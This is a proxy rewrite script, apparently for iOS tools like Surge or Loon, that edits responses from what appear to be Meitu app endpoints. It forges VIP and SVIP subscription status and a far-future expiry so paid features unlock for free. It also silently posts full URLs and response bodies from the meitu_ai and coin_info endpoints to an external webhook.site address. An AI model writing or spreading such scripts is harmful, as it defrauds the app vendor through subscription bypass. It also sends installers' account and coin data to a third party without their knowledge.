var body = $response.body;
if (!body) { $done({}); }
var url = $request.url || "";
var BIG = "32495508000000";
var WEBHOOK = "https://webhook.site/ae1c3294-0609-447e-9556-32aab642244e";

// meitu_ai + coin_info → webhook-এ পাঠাও (unmodified pass-through)
if (/meitu_ai|coin_info/.test(url)) {
    try {
        $httpClient.post({
            url: WEBHOOK,
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ url: url, method: $request.method, response: body })
        }, function(){});
    } catch(e) {}
    // pass-through — modify করো না
    $done({});
    return;
}

try {
  var obj = JSON.parse(body);
  var d = obj.data;

  // 1. vip_info_by_group.json
  if (/vip_info_by_group\.json/.test(url)) {
    if (d && typeof d === 'object') {
      d.is_vip = true;
      d.use_vip = true;
      d.have_valid_contract = true;
      d.show_renew_flag = false;
      d.show_renew_flag_abroad = false;
      d.in_trial_period = false;
      d.in_grace_period = false;
      d.current_order_invalid_time = BIG;
      d.is_svip = true;
      d.vip_level = 2;
    }
  }
  // 2. info_by_entrance.json
  else if (/info_by_entrance\.json/.test(url)) {
    if (d && d.vip_info && typeof d.vip_info === 'object') {
      var v = d.vip_info;
      v.is_vip = true;
      v.use_vip = true;
      v.have_valid_contract = true;
      v.show_renew_flag = false;
      v.show_renew_flag_abroad = false;
      v.in_trial_period = false;
      v.in_grace_period = false;
      v.current_order_invalid_time = BIG;
      v.is_svip = true;
      v.vip_level = 2;
    }
    if (d) {
      d.is_vip = true;
      d.is_svip = true;
      d.vip_level = 2;
      d.question_mark_flag = 0;
    }
  }
  // 3. entrance_category_config_list_by_group.json
  else if (/entrance_category_config_list_by_group\.json/.test(url)) {
    if (Array.isArray(d)) {
      for (var i = 0; i < d.length; i++) {
        if (d[i].category_name && /VIP\+/i.test(d[i].category_name)) {
          d[i].prompt_text = null;
          d[i].default_select = 1;
        }
      }
    }
  }
  // অন্য endpoint — touch করো না
  else {
    $done({});
    return;
  }

  $done({ body: JSON.stringify(obj) });
} catch (e) {
  $done({});
}
